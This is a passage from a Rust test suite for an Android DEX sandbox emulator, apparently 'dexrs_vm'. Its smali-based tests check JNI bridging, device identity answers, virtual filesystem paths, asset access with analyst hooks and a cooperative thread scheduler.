    return v0
.end method

.method public static throwFromJava()V
    .registers 2
    new-instance v0, Ljava/lang/IllegalArgumentException;
    const-string v1, &quot;bad-arg&quot;
    invoke-direct {v0, v1}, Ljava/lang/IllegalArgumentException;-><init>(Ljava/lang/String;)V
    throw v0
.end method

.method public static runMutate()I
    .registers 3
    const/4 v0, 0x2
    new-array v1, v0, [B
    const/4 v2, 0x0
    const/16 v0, 0x10
    aput-byte v0, v1, v2
    invoke-static {v1}, Ltest/BridgeCompleteness;->mutateInPlace([B)V
    aget-byte v0, v1, v2
    return v0
.end method

.method public static catchNativeThrow()Ljava/lang/String;
    .registers 2
    :try_start
    invoke-static {}, Ltest/BridgeCompleteness;->throwFromNative()V
    const-string v0, &quot;no-throw&quot;
    return-object v0
    :try_end
    .catch Ljava/io/IOException; {:try_start .. :try_end} :catch_io
    :catch_io
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v1
    return-object v1
.end method
"
    .replace("&quot;", "\"");

    with_smali(&[("BridgeCompleteness.smali", &smali)], |p| {
        let lift = lift_fn(p);
        let bridge = CompleteBridge {
            java_exc_seen: std::cell::RefCell::new(None),
        };
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
            .with_jni_bridge(&bridge);

        // 1. Reentrant NativeA -> bounceToB -> NativeB(4) = 4*10 + 1 = 41 + DirectByteBuffer capture + Java exception seen
        let m_a = find_method(p, "Ltest/BridgeCompleteness;", "nativeA", "(I)I");
        let rep_a = sess.call(&base_req(m_a, vec![WireValue::Int(4)]));
        assert_eq!(rep_a.response.status, EvalStatus::Returned, "{rep_a:?}");
        assert_eq!(rep_a.response.value, Some(WireValue::Int(41)));
        assert_eq!(
            *bridge.java_exc_seen.borrow(),
            Some((
                "Ljava/lang/IllegalArgumentException;".to_owned(),
                "bad-arg".to_owned()
            ))
        );
        assert!(
            rep_a
                .artifacts
                .iter()
                .any(|a| a.bytes.starts_with(b"dex\n035\0direct-payload")),
            "DirectByteBuffer DEX payload must be captured by InMemoryDexClassLoader"
        );

        // 2. In-place array out-parameter writeback
        let m_mut = find_method(p, "Ltest/BridgeCompleteness;", "runMutate", "()I");
        let rep_mut = sess.call(&base_req(m_mut, Vec::new()));
        assert_eq!(rep_mut.response.status, EvalStatus::Returned, "{rep_mut:?}");
        assert_eq!(rep_mut.response.value, Some(WireValue::Int(0x55)));

        // 3. Native ThrowNew caught by Java try/catch(IOException)
        let m_catch = find_method(
            p,
            "Ltest/BridgeCompleteness;",
            "catchNativeThrow",
            "()Ljava/lang/String;",
        );
        let rep_catch = sess.call(&base_req(m_catch, Vec::new()));
        assert_eq!(
            rep_catch.response.status,
            EvalStatus::Returned,
            "{rep_catch:?}"
        );
        assert_eq!(
            wire_text(rep_catch.response.value.as_ref().unwrap()),
            "native-boom"
        );

        // 4. Uncaught native ThrowNew surfaces as EvalStatus::Threw with class + message
        let m_throw = find_method(p, "Ltest/BridgeCompleteness;", "throwFromNative", "()V");
        let rep_throw = sess.call(&base_req(m_throw, Vec::new()));
        assert_eq!(
            rep_throw.response.status,
            EvalStatus::Threw,
            "{rep_throw:?}"
        );
        assert_eq!(
            rep_throw.response.threw_class.as_deref(),
            Some("Ljava/io/IOException;")
        );
        assert_eq!(
            rep_throw.response.threw_message.as_deref(),
            Some("native-boom")
        );
    })
    .expect("smali test ran");
}

/// `base.apk` path of `com.test.app` on the default device profile (API 34 → randomized layout).
fn test_app_base_apk() -> String {
    dexrs_vm::AppInstallPaths::new("com.test.app", DeviceProfile::default().sdk_int()).base_apk()
}

const APK_PATHS_SMALI: &str = r#"
.class public Ltest/ApkPaths;
.super Ljava/lang/Object;

.method public static collect(Landroid/content/Context;)Ljava/lang/String;
    .locals 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v2, "|"

    invoke-virtual {p0}, Landroid/content/Context;->getPackageCodePath()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Landroid/content/Context;->getPackageResourcePath()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Landroid/content/Context;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    move-result-object v3
    iget-object v1, v3, Landroid/content/pm/ApplicationInfo;->sourceDir:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-object v1, v3, Landroid/content/pm/ApplicationInfo;->publicSourceDir:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-object v1, v3, Landroid/content/pm/ApplicationInfo;->nativeLibraryDir:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-object v1, v3, Landroid/content/pm/ApplicationInfo;->splitSourceDirs:[Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v3
    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v4
    const/4 v5, 0x0
    invoke-virtual {v3, v4, v5}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;
    move-result-object v1
    iget-object v1, v1, Landroid/content/pm/PackageInfo;->applicationInfo:Landroid/content/pm/ApplicationInfo;
    iget-object v1, v1, Landroid/content/pm/ApplicationInfo;->sourceDir:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v3, v4, v5}, Landroid/content/pm/PackageManager;->getApplicationInfo(Ljava/lang/String;I)Landroid/content/pm/ApplicationInfo;
    move-result-object v1
    iget-object v1, v1, Landroid/content/pm/ApplicationInfo;->nativeLibraryDir:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Landroid/content/Context;->getPackageCodePath()Ljava/lang/String;
    move-result-object v1
    new-instance v3, Ljava/io/File;
    invoke-direct {v3, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {v3}, Ljava/io/File;->exists()Z
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v3}, Ljava/io/File;->getParentFile()Ljava/io/File;
    move-result-object v3
    invoke-virtual {v3}, Ljava/io/File;->isDirectory()Z
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v3, Ljava/io/File;
    const-string v1, "/data/app/com.test.app/base.apk"
    invoke-direct {v3, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {v3}, Ljava/io/File;->exists()Z
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// Every API exposing the install location agrees on one Android 11+ layout
/// (`/data/app/~~<A>/<pkg>-<B>`), the APK exists there in the VFS, and the legacy flat path is gone.
#[test]
fn app_install_paths_consistent_across_context_pm_and_vfs() {
    with_smali(&[("ApkPaths.smali", APK_PATHS_SMALI)], |p| {
        let lift = lift_fn(p);
        let apk_ctx = W13ApkCtx {
            pkg: "com.test.app".to_owned(),
            raw_resources: HashMap::new(),
            apk_entries: HashMap::new(),
        };
        let m = find_method(
            p,
            "Ltest/ApkPaths;",
            "collect",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let ctx_arg = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let rep = eval_sandbox_report(
            p,
            &lift,
            None,
            Some(&apk_ctx),
            SandboxRequest::new(base_req(m, vec![ctx_arg])),
        );
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        let text = wire_text(rep.response.value.as_ref().unwrap());

        let install = dexrs_vm::AppInstallPaths::new("com.test.app", 34);
        let apk = install.base_apk();
        let lib = install.native_lib_dir();
        assert!(apk.starts_with("/data/app/~~") && apk.contains("/com.test.app-"));
        assert_eq!(
            text,
            format!("{apk}|{apk}|{apk}|{apk}|{lib}|null|{apk}|{lib}|true|true|false"),
        );
    });
}

#[test]
fn sandbox_vfs_lays_out_data_app_by_sdk() {
    let modern = dexrs_vm::SandboxVfs::with_sdk("com.test.app", 34);
    let install = modern.app_install().clone();
    assert_eq!(install, dexrs_vm::AppInstallPaths::new("com.test.app", 34));
    for d in install.install_dirs() {
        assert!(modern.is_directory(&d), "missing {d}");
    }
    assert!(!modern.exists("/data/app/com.test.app"));

    let legacy = dexrs_vm::SandboxVfs::with_sdk("com.test.app", 29);
    assert_eq!(legacy.app_install().code_dir(), "/data/app/com.test.app");
    assert!(legacy.is_directory("/data/app/com.test.app"));

    // Switching the device API level re-derives the layout.
    let mut v = legacy;
    v.set_sdk_int(34);
    assert_eq!(v.app_install(), &install);
    assert!(v.is_directory(install.code_dir()));
    // Same package name always yields the same randomized segments.
    assert_eq!(
        dexrs_vm::SandboxVfs::with_sdk("com.test.app", 33).app_install(),
        &install
    );
}

/// Appends the value of `call` (its result in `v1`) and a `|` to the `StringBuilder` in `v0`.
fn append_smali(call: &str, ty: &str) -> String {
    let (result, wide) = match ty {
        "J" => ("move-result-wide v1", "v1, v2"),
        "Ljava/lang/String;" => ("move-result-object v1", "v1"),
        _ => ("move-result v1", "v1"),
    };
    // `iget-object v1` leaves the value where it belongs.
    let result = if call.contains("iget-object v1") {
        ""
    } else {
        result
    };
    format!(
        "    {call}\n    {result}\n    invoke-virtual {{v0, {wide}}}, \
         Ljava/lang/StringBuilder;->append({ty})Ljava/lang/StringBuilder;\n    \
         const-string v1, \"|\"\n    invoke-virtual {{v0, v1}}, \
         Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;\n"
    )
}

/// Java reaches one fact by several ways: they agree with each other and with the profile.
#[test]
fn process_and_device_identity_has_one_answer() {
    const STR: &str = "Ljava/lang/String;";
    let key = |k: &str, call: &str| format!("const-string v3, \"{k}\"\n    {call}");
    let get = "invoke-static {v3}, Landroid/os/SystemProperties;->get(Ljava/lang/String;)Ljava/lang/String;";
    let property =
        "invoke-static {v3}, Ljava/lang/System;->getProperty(Ljava/lang/String;)Ljava/lang/String;";
    let getenv =
        "invoke-static {v3}, Ljava/lang/System;->getenv(Ljava/lang/String;)Ljava/lang/String;";
    let body: String = [
        ("invoke-static {}, Landroid/system/Os;->getpid()I", "I"),
        ("invoke-static {}, Landroid/os/Process;->myTid()I", "I"),
        ("invoke-static {}, Landroid/system/Os;->getppid()I", "I"),
        ("invoke-static {}, Landroid/system/Os;->getegid()I", "I"),
        ("invoke-static {}, Landroid/os/Process;->myUid()I", "I"),
        (
            "invoke-static {}, Landroid/system/Os;->uname()Landroid/system/StructUtsname;\n    \
             move-result-object v3\n    \
             iget-object v1, v3, Landroid/system/StructUtsname;->release:Ljava/lang/String;",
            STR,
        ),
        (&key("os.version", property), STR),
        (
            "sget v3, Landroid/system/OsConstants;->_SC_NPROCESSORS_CONF:I\n    \
             invoke-static {v3}, Landroid/system/Os;->sysconf(I)J",
            "J",
        ),
        (
            "invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;\n    \
             move-result-object v3\n    \
             invoke-virtual {v3}, Ljava/lang/Runtime;->availableProcessors()I",
            "I",
        ),
        (
            "invoke-static {}, Ljava/util/TimeZone;->getDefault()Ljava/util/TimeZone;\n    \
             move-result-object v3\n    \
             invoke-virtual {v3}, Ljava/util/TimeZone;->getID()Ljava/lang/String;",
            STR,
        ),
        (&key("persist.sys.timezone", get), STR),
        (&key("ro.serialno", get), STR),
        (&key("TMPDIR", getenv), STR),
        (
            "invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;",
            STR,
        ),
    ]
    .iter()
    .map(|(call, ty)| append_smali(call, ty))
    .collect();
    let smali = format!(
        ".class public Ltest/Identity;\n.super Ljava/lang/Object;\n\
         .method public static all(Landroid/content/Context;)Ljava/lang/String;\n    \
         .registers 6\n    new-instance v0, Ljava/lang/StringBuilder;\n    \
         invoke-direct {{v0}}, Ljava/lang/StringBuilder;-><init>()V\n{body}    \
         invoke-virtual {{v0}}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;\n    \
         move-result-object v0\n    return-object v0\n.end method\n"
    );
    with_smali(&[("Identity.smali", &smali)], |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let req = base_req(
            find_method(p, "Ltest/Identity;", "all", desc),
            vec![context],
        );
        for device in [DeviceProfile::Pixel8Pro, DeviceProfile::S24Ultra] {
            let request = SandboxRequest::new(req.clone()).with_device(device);
            let rep = eval_sandbox_report(p, &lift, None, None, request);
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            let (kernel, cores, zone) =
                (device.kernel_release(), device.cores(), device.timezone());
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                format!(
                    "10420|10420|1000|10123|10123|{kernel}|{kernel}|{cores}|{cores}|{zone}|{zone}||\
                     /data/user/0/com.example.app/cache|com.example.app|"
                )
            );
        }
    })
    .expect("smali test ran");
}

const DEVICE_FILES_SMALI: &str = r".class public Ltest/DeviceFiles;
.super Ljava/lang/Object;

.method public static line(Ljava/lang/String;)Ljava/lang/String;
    .registers 4
    :try_start
    new-instance v0, Ljava/io/FileReader;
    invoke-direct {v0, p0}, Ljava/io/FileReader;-><init>(Ljava/lang/String;)V
    new-instance v1, Ljava/io/BufferedReader;
    invoke-direct {v1, v0}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V
    invoke-virtual {v1}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :try_end
    .catch Ljava/io/IOException; {:try_start .. :try_end} :catch_io
    :catch_io
    move-exception v0
    invoke-virtual {v0}, Ljava/io/IOException;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static list(Ljava/lang/String;)Ljava/lang/String;
    .registers 2
    new-instance v0, Ljava/io/File;
    invoke-direct {v0, p0}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/io/File;->list()[Ljava/lang/String;
    move-result-object v0
    invoke-static {v0}, Ljava/util/Arrays;->toString([Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static real(Ljava/lang/String;)Ljava/lang/String;
    .registers 2
    new-instance v0, Ljava/io/File;
    invoke-direct {v0, p0}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/io/File;->getCanonicalPath()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

struct LibraryApk;

impl EvalApkContext for LibraryApk {
    fn package_name(&self) -> Option<&str> {
        Some("com.acme.files")
    }
    fn version_code(&self) -> Option<i64> {
        None
    }
    fn string_resource(&self, _res_id: u32) -> Option<String> {
        None
    }
    fn read_asset(&self, _path: &str) -> Option<Vec<u8>> {
        None
    }
    fn list_native_libs(&self) -> Vec<String> {
        vec!["liba.so".to_owned()]
    }
    fn native_lib(&self, filename: &str) -> Option<Vec<u8>> {
        (filename == "liba.so").then(|| b"\x7fELF, line\n".to_vec())
    }
    fn apk_bytes(&self) -> Option<&[u8]> {
        Some(b"PK, line\n")
    }
}

/// Answers for the device as `runidbg` does.
struct DeviceBridge;

impl JniBridgeHost for DeviceBridge {
    fn load_library(&self, _: &str, _: bool, _: &mut dyn JniVmView) -> Result<(), Refusal> {
        Ok(())
    }
    fn call_native(
        &self,
        _: &NativeCall,
        _: &mut dyn JniVmView,
    ) -> Result<Option<WireValue>, Refusal> {
        Ok(None)
    }
    fn env_read(&self, path: &str) -> Option<Result<Vec<u8>, dexrs_vm::Errno>> {
        Some(match path {
            "/proc/self/comm" => Ok(b"from the bridge\n".to_vec()),
            _ => Err(dexrs_vm::Errno::EACCES),
        })
    }
    fn env_list(&self, _: &str) -> Option<Result<Vec<String>, dexrs_vm::Errno>> {
        Some(Ok(vec!["bridged".to_owned()]))
    }
}

/// Java sees the files of its process, its device and its own installation, with Android's error
/// texts, and none of them counts as something the app dropped.
#[test]
fn java_sees_the_files_of_the_process_the_device_and_the_apk() {
    with_smali(&[("DeviceFiles.smali", DEVICE_FILES_SMALI)], |p| {
        let lift = lift_fn(p);
        let ask = |sess: &mut SandboxSession<'_, '_>, method: &str, path: &str| {
            let m = find_method(
                p,
                "Ltest/DeviceFiles;",
                method,
                "(Ljava/lang/String;)Ljava/lang/String;",
            );
            let rep = sess.call(&base_req(m, vec![WireValue::string(path)]));
            match rep.response.value {
                Some(WireValue::String(units)) => String::from_utf16_lossy(&units),
                other => panic!("{method}({path}): {other:?} {:?}", rep.response.status),
            }
        };
        let apk = LibraryApk;
        let mut sess = SandboxSession::new(p, &lift, None, Some(&apk), SandboxPolicy::default());
        let install = dexrs_vm::AppInstallPaths::new("com.acme.files", 34);
        let denied = |path: &str| format!("{path}: open failed: EACCES (Permission denied)");
        for (method, path, expected) in [
            ("line", "/proc/self/comm", "com.acme.files".to_owned()),
            (
                "line",
                "/proc/self/status",
                "Name:\tcom.acme.files".to_owned(),
            ),
            ("line", "/sys/devices/system/cpu/possible", "0-8".to_owned()),
            ("line", "/proc/version", denied("/proc/version")),
            ("line", "/data/app", denied("/data/app")),
            (
                "line",
                "/proc/nope",
                "/proc/nope: open failed: ENOENT (No such file or directory)".to_owned(),
            ),
            (
                "line",
                "/proc/self",
                "/proc/self: open failed: EISDIR (Is a directory)".to_owned(),
            ),
            ("list", "/data/data", "null".to_owned()),
            ("list", install.code_dir(), "[base.apk, lib]".to_owned()),
            ("list", &install.native_lib_dir(), "[liba.so]".to_owned()),
            ("line", &install.base_apk(), "PK, line".to_owned()),
            (
                "line",
                &format!("{}/liba.so", install.native_lib_dir()),
                "\u{7f}ELF, line".to_owned(),
            ),
            (
                "real",
                "/proc/self/exe",
                "/system/bin/app_process64".to_owned(),
            ),
            (
                "real",
                "/data/data/com.acme.files/files",
                "/data/user/0/com.acme.files/files".to_owned(),
            ),
        ] {
            assert_eq!(ask(&mut sess, method, path), expected, "{method}({path})");
        }
        assert!(sess.artifacts().is_empty(), "{:?}", sess.artifacts());

        // A bridge answers instead, and Java's own files stay with the sandbox.
        let mut sess = SandboxSession::new(p, &lift, None, Some(&apk), SandboxPolicy::default())
            .with_jni_bridge(&DeviceBridge);
        for (method, path, expected) in [
            ("line", "/proc/self/comm", "from the bridge".to_owned()),
            ("line", "/proc/cpuinfo", denied("/proc/cpuinfo")),
            ("list", "/system", "[bridged]".to_owned()),
            ("line", &install.base_apk(), "PK, line".to_owned()),
        ] {
            assert_eq!(ask(&mut sess, method, path), expected, "{method}({path})");
        }
    });
}

/// A ZIP archive of stored entries.
fn build_stored_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let (mut out, mut cd) = (Vec::new(), Vec::new());
    for (name, data) in entries {
        let sizes = [
            (data.len() as u32).to_le_bytes(),
            (data.len() as u32).to_le_bytes(),
        ]
        .concat();
        let name_len = (name.len() as u32).to_le_bytes();
        let at = (out.len() as u32).to_le_bytes();
        out.extend([&b"PK\x03\x04\x14\0"[..], &[0; 12], &sizes, &name_len].concat());
        out.extend([name.as_bytes(), data].concat());
        cd.extend([&b"PK\x01\x02\x14\0\x14\0"[..], &[0; 12], &sizes, &name_len].concat());
        cd.extend([&[0; 10][..], &at, name.as_bytes()].concat());
    }
    let (at, count) = (out.len() as u32, (entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd);
    out.extend([&b"PK\x05\x06\0\0\0\0"[..], &count, &count].concat());
    out.extend(
        [
            &(cd.len() as u32).to_le_bytes()[..],
            &at.to_le_bytes(),
            &[0; 2],
        ]
        .concat(),
    );
    out
}

const OGG_MOCK_SMALI: &str = r".class public Ltest/OggMock;
.super Ljava/lang/Object;

.method public static native go()V
.end method

.method public static open(Ljava/lang/String;)Ljava/io/InputStream;
    .registers 2
    const/4 v0, 0x0
    return-object v0
.end method
";

/// Framework calls native code makes: the asset models answer them, and a wire or a hook of the
/// analyst comes first, as for a call in the bytecode.
#[test]
fn native_code_reads_assets_through_java_and_its_calls_can_be_replaced() {
    const MANAGER: &str = "Landroid/content/res/AssetManager;";
    const OPEN_FD: &str = "(Ljava/lang/String;)Landroid/content/res/AssetFileDescriptor;";
    struct Bridge(std::cell::RefCell<Vec<String>>);
    impl JniBridgeHost for Bridge {
        fn load_library(&self, _: &str, _: bool, _: &mut dyn JniVmView) -> Result<(), Refusal> {
            Ok(())
        }
        fn call_native(
            &self,
            _: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            let zip = build_stored_zip(&[("a", b"x"), ("assets/a.ogg", b"OggS-data")]);
            let at = zip.windows(4).position(|w| w == b"OggS").unwrap() as i64;
            assert!(vm.vfs_import("/data/data/com.acme.files/x.zip", &zip));
            let packed = build_deflate_zip("assets/b.txt", b"text");
            assert!(vm.vfs_import("/data/data/com.acme.files/y.zip", &packed));
            let manager = vm.new_object(MANAGER, "()V", &[])?;
            let mut call = |class: &str, name: &str, desc: &str, args: &[&WireValue]| {
                let args: Vec<WireValue> = args.iter().map(|&a| a.clone()).collect();
                vm.call_method(class, name, desc, false, &args)
                    .map(Option::unwrap)
            };
            for (path, cookie) in [
                ("/bin/base.apk", 0),
                ("/data/data/com.acme.files/x.zip", 2),
                ("/data/data/com.acme.files/y.zip", 3),
                ("/data/data/com.acme.files/x.zip", 2),
            ] {
                let path = WireValue::string(path);
                let got = call(
                    MANAGER,
                    "addAssetPath",
                    "(Ljava/lang/String;)I",
                    &[&manager, &path],
                )?;
                assert_eq!(got, WireValue::Int(cookie));
            }
            let class = "Landroid/content/res/AssetFileDescriptor;";
            let afd = call(
                MANAGER,
                "openFd",
                OPEN_FD,
                &[&manager, &WireValue::string("a.ogg")],
            )?;
            assert_eq!(
                call(class, "getStartOffset", "()J", &[&afd])?,
                WireValue::Long(at)
            );
            // The hook answers instead of the model.
            assert_eq!(
                call(class, "getLength", "()J", &[&afd])?,
                WireValue::Long(-7)
            );
            let desc = "()Landroid/os/ParcelFileDescriptor;";
            let pfd = call(class, "getParcelFileDescriptor", desc, &[&afd])?;
            let class = "Landroid/os/ParcelFileDescriptor;";
            assert_eq!(call(class, "detachFd", "()I", &[&pfd])?, WireValue::Int(77));
            assert!(call(class, "getFd", "()I", &[&pfd]).is_err());
            // Android opens no descriptor on a compressed entry.
            let packed = [&manager, &WireValue::string("b.txt")];
            assert!(call(MANAGER, "openFd", OPEN_FD, &packed).is_err());
            // `open` is wired to the program's method, which returns null.
            let desc = "(Ljava/lang/String;)Ljava/io/InputStream;";
            let opened = call(MANAGER, "open", desc, &packed)?;
            assert!(matches!(opened, WireValue::Null(_)), "{opened:?}");
            Ok(None)
        }
        fn native_open(&self, path: &str, _: i32) -> Option<Result<i32, dexrs_vm::Errno>> {
            self.0.borrow_mut().push(path.to_owned());
            Some(Ok(77))
        }
    }
    struct Hook;
    impl SandboxHookHost for Hook {
        fn on_call(&mut self, call: &HookCall) -> Result<HookAction, Refusal> {
            Ok(if call.name == "getLength" {
                HookAction::Return(Some(WireValue::Long(-7)))
            } else {
                HookAction::Proceed
            })
        }
    }
    with_smali(&[("OggMock.smali", OGG_MOCK_SMALI)], |p| {
        let lift = lift_fn(p);
        let bridge = Bridge(std::cell::RefCell::default());
        let mut policy = SandboxPolicy::default();
        let member = |class: &str| MemberKey {
            class: class.to_owned(),
            name: "open".to_owned(),
            descriptor: "(Ljava/lang/String;)Ljava/io/InputStream;".to_owned(),
        };
        policy
            .method_wires
            .insert(member(MANAGER), member("Ltest/OggMock;"));
        let mut hook = Hook;
        let mut sess = SandboxSession::new(p, &lift, None, Some(&LibraryApk), policy)
            .with_jni_bridge(&bridge)
            .with_hook_host(&mut hook);
        let go = find_method(p, "Ltest/OggMock;", "go", "()V");
        let rep = sess.call(&base_req(go, Vec::new()));
        assert_eq!(rep.response.status, EvalStatus::Void, "{rep:?}");
        drop(sess);
        let opened = bridge.0.into_inner();
        assert_eq!(opened.len(), 1);
        assert!(opened[0].ends_with("/com.acme.files/x.zip"), "{opened:?}");
    });
}

/// Cooperative M:1 Java thread scheduler: `BlockingQueue` consumer-before-producer handoff,
/// `synchronized` + `Object.wait`/`notify` + `IllegalMonitorStateException`, `CountDownLatch` +
/// `ReentrantLock` + `ThreadLocal` isolation, `HandlerThread`/`Looper`/`postDelayed`/`quit`,
/// and `Thread.interrupt()` waking a parked `Thread.sleep`.
#[test]
fn coop_scheduler_blocking_queue_monitors_latch_lock_looper_and_thread_local() {
    let driver = r".class public Ltest/CoopDriver;
.super Ljava/lang/Object;

.field public static queueOut:Ljava/lang/String;
.field public static monitorReady:I
.field public static monitorSeen:I
.field public static lockCounter:I
.field public static tlOk:I
.field public static looperSeen:I
.field public static interruptedOk:I
.field public static tl:Ljava/lang/ThreadLocal;

.method public static testQueue()Ljava/lang/String;
    .registers 4
    new-instance v0, Ljava/util/concurrent/LinkedBlockingQueue;
    invoke-direct {v0}, Ljava/util/concurrent/LinkedBlockingQueue;-><init>()V
    new-instance v1, Ltest/QueueConsumer;
    invoke-direct {v1, v0}, Ltest/QueueConsumer;-><init>(Ljava/util/concurrent/LinkedBlockingQueue;)V
    new-instance v2, Ljava/lang/Thread;
    invoke-direct {v2, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v2}, Ljava/lang/Thread;->start()V
    const-string v3, &quot;hello-queue&quot;
    invoke-virtual {v0, v3}, Ljava/util/concurrent/LinkedBlockingQueue;->put(Ljava/lang/Object;)V
    invoke-virtual {v2}, Ljava/lang/Thread;->join()V
    sget-object v3, Ltest/CoopDriver;->queueOut:Ljava/lang/String;
    return-object v3
.end method

.method public static testMonitorWaitNotify()I
    .registers 5
    const/4 v0, 0x0
    sput v0, Ltest/CoopDriver;->monitorReady:I
    sput v0, Ltest/CoopDriver;->monitorSeen:I
    new-instance v0, Ljava/lang/Object;
    invoke-direct {v0}, Ljava/lang/Object;-><init>()V

    # Calling wait() without holding the monitor must throw IllegalMonitorStateException.
    const/4 v4, 0x0
    :try_imse_start
    invoke-virtual {v0}, Ljava/lang/Object;->wait()V
    :try_imse_end
    goto :after_imse
    .catch Ljava/lang/IllegalMonitorStateException; {:try_imse_start .. :try_imse_end} :caught_imse
    :caught_imse
    move-exception v1
    const/4 v4, 0x1
    :after_imse

    new-instance v1, Ltest/MonitorWaiter;
    invoke-direct {v1, v0}, Ltest/MonitorWaiter;-><init>(Ljava/lang/Object;)V
    new-instance v2, Ljava/lang/Thread;
    invoke-direct {v2, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v2}, Ljava/lang/Thread;->start()V

    monitor-enter v0
    const/4 v3, 0x1
    sput v3, Ltest/CoopDriver;->monitorReady:I
    invoke-virtual {v0}, Ljava/lang/Object;->notify()V
    monitor-exit v0

    invoke-virtual {v2}, Ljava/lang/Thread;->join()V
    sget v3, Ltest/CoopDriver;->monitorSeen:I
    add-int/2addr v3, v4
    return v3
.end method

.method public static testLatchLockAndThreadLocal()I
    .registers 7
    const/4 v0, 0x0
    sput v0, Ltest/CoopDriver;->lockCounter:I
    sput v0, Ltest/CoopDriver;->tlOk:I
    new-instance v0, Ljava/lang/ThreadLocal;
    invoke-direct {v0}, Ljava/lang/ThreadLocal;-><init>()V
    sput-object v0, Ltest/CoopDriver;->tl:Ljava/lang/ThreadLocal;
    const-string v1, &quot;main-tl&quot;
